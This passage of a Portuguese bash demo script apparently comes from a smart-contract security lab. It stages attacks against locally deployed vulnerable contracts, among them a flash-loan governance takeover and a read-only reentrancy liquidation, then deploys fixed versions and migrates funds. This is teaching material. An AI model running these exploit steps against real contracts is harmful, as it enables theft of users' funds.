  send "$ATTACKER_KEY" "$atk" 'attack(address)' "$v" --value "$RO_V" || true
  echo "  Vitima liquidada? $(cast call "$RO_L" 'liquidated(address)(bool)' "$v" --rpc-url "$RPC_URL")  (vulneravel: true, uma posicao saudavel foi liquidada; corrigido: false, o saque reverte)"
}
atk_gov() {
  mark critica "Ataque: governanca por flash loan" "iniciado pelo demo.sh"
  local g="${TARGET[gov]}" atk id
  [ -n "$g" ] && [ -n "$GOV_L" ] || { echo "  Sem governor: use 1) Preparar vitima (a wallet escolhida implanta token, flash lender e governor)."; return 0; }
  echo "  Alvo (${KIND[gov]}): governor $g | tesouro: $(eth "$g") | atacante (Eve, SEM tokens GOV): $ATTACKER"
  atk="$(deploy src/exploits/GovFlashAttacker.sol:GovFlashAttacker "$ATTACKER_KEY" 0 "$GOV_L" "$g")" || return 0
  id="$(cast call "$g" 'propose(address)(uint256)' "$atk" --from "$ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "  1) Eve propoe: o tesouro vai para o contrato dela ($atk). Proposta #$id (qualquer um pode propor)"
  send "$ATTACKER_KEY" "$g" 'propose(address)' "$atk" || true
  echo "  2) Num so tx: flash loan de 1.000 GOV, vota (peso = balanceOf atual), executa e devolve os tokens:"
  send "$ATTACKER_KEY" "$atk" 'attack(uint256,uint256)' "$id" "$(cast to-wei 1000)" || true
  echo "  Tesouro DEPOIS: $(eth "$g") | contrato da Eve: $(eth "$atk")"
}
tkn_of_val() { printf '%.2f' "$(cast format-units "$1" 18)"; }
tkn_of() { printf '%.2f' "$(cast format-units "$(cast call "$1" 'balanceOf(address)(uint256)' "$2" --rpc-url "$RPC_URL" | awk '{print $1}')" 18)"; }

# --- 3) Corrigir: implantar a versao corrigida e migrar os fundos ---------------
fix() {
  mark info "Correcao aplicada" "versao corrigida implantada pelo demo.sh"
  local k="$1" w="${VICTIM[$1]}" old="${TARGET[$1]}" v new l
  if [ "${KIND[$k]}" != vulneravel ]; then echo "  O alvo atual ja e a versao corrigida."; return 0; fi
  echo "  Contratos sao imutaveis: nao da para dar patch. A correcao e implantar a versao nova e migrar os fundos."
  case "$k" in
    reentrancy)
      v="$(cast call "$old" 'balanceOf(address)(uint256)' "$w" --rpc-url "$RPC_URL" | awk '{print $1}')"
      echo "  1) A vitima saca seu saldo do cofre vulneravel ($(cast format-units "$v" 18) ETH)..."
      if [ "$v" = 0 ] || ! send "$w" "$old" 'withdraw()'; then v=0; echo "     Nada recuperado (tarde demais: o cofre ja foi drenado)."; fi
      echo "  2) Implanta o cofre corrigido e deposita de volta o que foi recuperado..."
      new="$(deploy src/fixed/ReentrancyVaultFixed.sol:ReentrancyVaultFixed "$w" 0)" || return 0
      if [ "$v" != 0 ]; then send "$w" "$new" 'deposit()' --value "$v" || true; fi ;;
    txorigin)
      v="$(cast balance "$old" --rpc-url "$RPC_URL")"
      echo "  1) A dona retira os fundos da carteira vulneravel ($(cast format-units "$v" 18) ETH)..."
      if [ "$v" = 0 ] || ! send "$w" "$old" 'transfer(address,uint256)' "$w" "$v"; then v=0; echo "     Nada recuperado (tarde demais?)."; fi
      echo "  2) Implanta a carteira corrigida (msg.sender em vez de tx.origin) com os fundos..."
      new="$(deploy src/fixed/TxOriginWalletFixed.sol:TxOriginWalletFixed "$w" "$v")" || return 0 ;;
    treasury)
      v="$(cast balance "$old" --rpc-url "$RPC_URL")"
      echo "  1) A dona retira os fundos da tesouraria vulneravel ($(cast format-units "$v" 18) ETH)..."
      if [ "$v" = 0 ] || ! send "$w" "$old" 'withdrawAll()'; then v=0; echo "     Nada recuperado (tarde demais?)."; fi
      echo "  2) Implanta a tesouraria corrigida (onlyOwner) com os fundos..."
      new="$(deploy src/fixed/UnprotectedTreasuryFixed.sol:UnprotectedTreasuryFixed "$w" "$v")" || return 0 ;;
    vault)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      echo "  Nao ha fundos a migrar: a vitima ja perdeu o deposito no vault vulneravel. Implanta o vault corrigido (cotas virtuais + exige >= 1 cota) para o mesmo token."
      new="$(deploy src/protocol/MiniVault.sol:MiniVaultFixed "$w" 0 "$VTOKEN")" || return 0 ;;
    replay)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      v="$(cast balance "$old" --rpc-url "$RPC_URL")"
      echo "  1) Migracao: o signer autoriza (por assinatura) a retirada do saldo restante ($(cast format-units "$v" 18) ETH) para o dev..."
      if [ "$v" = 0 ] || ! send "$w" "$old" 'withdraw(address,uint256,bytes)' "$w" "$v" "$(replay_sig "$old" "$w" "$v")"; then v=0; echo "     Nada recuperado (o cofre ja foi esvaziado)."; fi
      if [ "$v" = 0 ]; then v="$(cast to-wei 5)"; echo "     Reabastecendo o cofre corrigido com 5 ETH novos, para o teste ter o que proteger."; fi
      echo "  2) Implanta o cofre corrigido (digest com chainId + endereco + nonce)..."
      new="$(deploy src/fixed/SignatureReplayVaultFixed.sol:SignatureReplayVaultFixed "$w" "$v" "$(account_addr 6)")" || return 0 ;;
    ro)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      echo "  Implanta a pool corrigida (cotas queimadas antes do envio; price() reverte durante um saque) e um consumidor novo; a vitima reabre a posicao."
      new="$(deploy src/fixed/ReadOnlyReentrancyPoolFixed.sol:SharePoolFixed "$w" 0)" || return 0
      RO_L="$(deploy src/vulnerable/ReadOnlyReentrancyPool.sol:ShareLender "$w" 0 "$new")" || return 0
      send "$w" "$new" 'deposit()' --value "$RO_V" >/dev/null || return 0
      send "$w" "$RO_L" 'registerDebt(uint256)' "$(echo "$RO_V*8/10" | bc)" >/dev/null || return 0 ;;
    gov)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      echo "  Implanta token com checkpoints + governor com snapshot (voto = saldo no bloco da proposta) e um novo tesouro de 2 ETH."
      GOV_T="$(deploy src/fixed/SnapshotGovernorFixed.sol:GovTokenVotes "$w" 0)" || return 0
      GOV_L="$(deploy src/mocks/SimpleFlashLender.sol:SimpleFlashLender "$w" 0 "$GOV_T" 0)" || return 0
      send "$w" "$GOV_T" 'mint(address,uint256)' "$GOV_L" "$(cast to-wei 1000)" >/dev/null || return 0
      send "$w" "$GOV_T" 'mint(address,uint256)' "$w" "$(cast to-wei 400)" >/dev/null || return 0
      new="$(deploy src/fixed/SnapshotGovernorFixed.sol:SnapshotGovernorFixed "$w" "$(cast to-wei 2)" "$GOV_T" "$(cast to-wei 600)")" || return 0 ;;
    liq)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      local ea; ea="$(cast call "$SWAP_A" 'balanceOf(address)(uint256)' "$ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')"
      if [ "$ea" != 0 ]; then ea="$(cast to-wei 13050)"; echo "  0) A Eve devolve ao par o A que tirou (restaura o preco ~1:1 antes do mercado novo)."
        send "$ATTACKER_KEY" "$SWAP_A" 'mint(address,uint256)' "$ATTACKER" "$ea" >/dev/null; send "$ATTACKER_KEY" "$SWAP_A" 'approve(address,uint256)' "$SWAP_R" "$ea" >/dev/null
        send "$ATTACKER_KEY" "$SWAP_R" 'swapExactTokensForTokens(uint256,uint256,address,address,address,uint256)' "$ea" 0 "$SWAP_A" "$SWAP_B" "$ATTACKER" 99999999999 >/dev/null || true; fi
      echo "  Implanta um mercado novo que le o preco por TWAP (media no tempo, 5 min) e liquida no maximo 50% da divida, no MESMO par."
      x="$(deploy src/protocol/PriceSources.sol:TwapPriceSource "$w" 0 "$LQ_P" "$SWAP_B" 300)" || return 0
      new="$(deploy src/protocol/MiniLend.sol:MiniLend "$w" 0 "$SWAP_B" "$SWAP_A" "$x" 5000)" || return 0
      send "$w" "$SWAP_A" 'mint(address,uint256)' "$w" "$(cast to-wei 300000)" >/dev/null; send "$w" "$SWAP_A" 'approve(address,uint256)' "$new" "$(cast max-uint)" >/dev/null
      send "$w" "$new" 'supply(uint256)' "$(cast to-wei 300000)" >/dev/null || return 0 ;;
    sandwich)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      echo "  Implanta o roteador corrigido (amountOutMin + deadline) sobre a MESMA fabrica e o MESMO pool."
      new="$(deploy src/protocol/MiniSwapRouter.sol:MiniSwapRouter "$w" 0 "$SWAP_F")" || return 0 ;;
    proxy)
      [ -n "$old" ] || { echo "  Nada para corrigir: prepare a vitima primeiro (opcao 1)."; return 0; }
      v="$(cast balance "$old" --rpc-url "$RPC_URL")"
      echo "  1) O dev tenta ser o primeiro: initialize(dev) e sweep(dev) no proxy vulneravel ($(cast format-units "$v" 18) ETH)..."
      if [ "$v" = 0 ] || ! { send "$w" "$old" 'initialize(address)' "$w" && send "$w" "$old" 'sweep(address)' "$w"; }; then v=0; echo "     Nada recuperado (tarde demais: o atacante ja tomou o proxy)."; fi
      echo "  2) Implanta logica + proxy corrigido, com initialize(dev) ATOMICO no construtor, e so depois envia os fundos..."
      l="$(deploy src/fixed/UninitializedProxyFixed.sol:VaultLogicFixed "$w" 0)" || return 0
      new="$(deploy src/fixed/UninitializedProxyFixed.sol:VaultProxyFixed "$w" 0 "$l" "$(cast calldata 'initialize(address)' "$w")")" || return 0
      if [ "$v" = 0 ]; then v="$(cast to-wei 1)"; echo "     Reabastecendo o proxy corrigido com 1 ETH novo, para o teste ter o que proteger."; fi
      send "$w" "$new" --value "$v" || true ;;
    overflow)
      new="$(addr UncheckedBatchTokenFixed)"
      echo "  O token passa a ser a versao sem unchecked (ja implantada pelo lab.sh)." ;;
    flash)
      new="$(addr LendingPoolFixed)"
      echo "  O protocolo passa a usar o pool com oraculo externo (ja implantado pelo lab.sh)." ;;
  esac
  TARGET[$k]="$new"; KIND[$k]=corrigido
  echo "  Alvo atual agora: $new (corrigido). Ataque de novo (opcao 2) para ver falhar."
}

# --- Menus ---------------------------------------------------------------------
submenu() { # <chave> <titulo> <funcao-de-ataque>
  local k="$1" opt
  while true; do
    printf '\n---- %s ----\n alvo atual: %s (%s) | vitima: %s\n' "$2" "${TARGET[$k]}" "${KIND[$k]}" "${VICTIM[$k]}"
    echo " 1) Preparar vitima (escolher wallet e valor)"
    echo " 2) Atacar o alvo atual"
    echo " 3) Corrigir (implantar a versao corrigida e migrar os fundos)"
    echo " 4) Voltar"
    read -r -p "Opcao: " opt || return 0
    case "$opt" in
      1)
        if [ "$k" = flash ] || [ "$k" = overflow ]; then echo "  Sem wallet vitima aqui: o alvo ja existe no deploy do lab."; else prepare "$k"; fi ;;
      2) "$3" ;;
      3) fix "$k" ;;
      4) return 0 ;;
      *) echo "Opcao invalida." ;;
    esac
  done
}

# Nao ha como reverter o estado numa rede de verdade. "Restaurar" reimplanta Deploy + DeployProtocol (enderecos novos,
# lidos de novo do broadcast); fundos ja perdidos continuam perdidos, como numa chain de verdade.
redeploy() {
  local log a b; log="$(mktemp)"
  forge script script/Deploy.s.sol --rpc-url "$RPC_URL" --private-key "$OWNER_KEY" --broadcast >"$log" 2>&1 || { tail -5 "$log"; return 1; }
  a="$(grep -o 'TokenA (WETH): *0x[0-9a-fA-F]*' "$log" | grep -o '0x.*')"; b="$(grep -o 'TokenB (XMR): *0x[0-9a-fA-F]*' "$log" | grep -o '0x.*')"
  TOKEN_A="$a" TOKEN_B="$b" forge script script/DeployProtocol.s.sol --rpc-url "$RPC_URL" --private-key "$OWNER_KEY" --broadcast >"$log" 2>&1 || { tail -5 "$log"; return 1; }
  rm -f "$log"
}

restore() {
  echo "  Reimplantando os contratos do laboratorio..."
  redeploy || { echo "  Falhou o novo deploy."; return 0; }
  init_targets; echo "  Contratos novos no ar (alvos voltam ao estado inicial)."
}

init_targets
echo "Demonstracoes prontas (rede multi-node em $RPC_URL). Atacante = Conta #1 ($ATTACKER)."
while true; do
  cat <<'EOF'

------------ DEMONSTRACOES ------------
 1) Reentrancia            (cofre drenado)
 2) tx.origin / phishing   (carteira esvaziada pela vitima)
 3) Sem controle de acesso (tesouraria esvaziada por qualquer um)
 4) Flash loan + oraculo   (pool de emprestimo drenado)
 5) Overflow em unchecked  (tokens criados do nada)
 6) Proxy nao inicializado (initialize() aberto)
 7) Replay de assinatura  (mesma assinatura, varios saques)
 8) Inflacao do 1o depositor (vault de cotas)
 9) Sanduiche / slippage   (troca sanduichada por MEV)
 10) Liquidacao abusiva    (preco spot manipulado)
 11) Governanca por flash loan (tesouro tomado por voto emprestado)
 12) Reentrancia somente-leitura (view distorcida no callback)
 r) Restaurar estado inicial (reimplanta os contratos)
 s) Sair
---------------------------------------
EOF
  read -r -p "Opcao: " opt || break
  case "$opt" in
    1) submenu reentrancy "REENTRANCIA" atk_reentrancy ;;
    2) submenu txorigin "TX.ORIGIN / PHISHING" atk_txorigin ;;
    3) submenu treasury "SEM CONTROLE DE ACESSO" atk_treasury ;;
    4) submenu flash "FLASH LOAN + ORACULO" atk_flash ;;
    5) submenu overflow "OVERFLOW EM UNCHECKED" atk_overflow ;;
    6) submenu proxy "PROXY NAO INICIALIZADO" atk_proxy ;;
    7) submenu replay "REPLAY DE ASSINATURA" atk_replay ;;
    8) submenu vault "INFLACAO DO 1o DEPOSITANTE" atk_vault ;;
    9) submenu sandwich "SANDUICHE / SLIPPAGE" atk_sandwich ;;
    10) submenu liq "LIQUIDACAO ABUSIVA" atk_liq ;;
    11) submenu gov "GOVERNANCA POR FLASH LOAN" atk_gov ;;
    12) submenu ro "REENTRANCIA SOMENTE-LEITURA" atk_ro ;;
    r) restore ;;
    s) break ;;
    *) echo "Opcao invalida." ;;
  esac
done
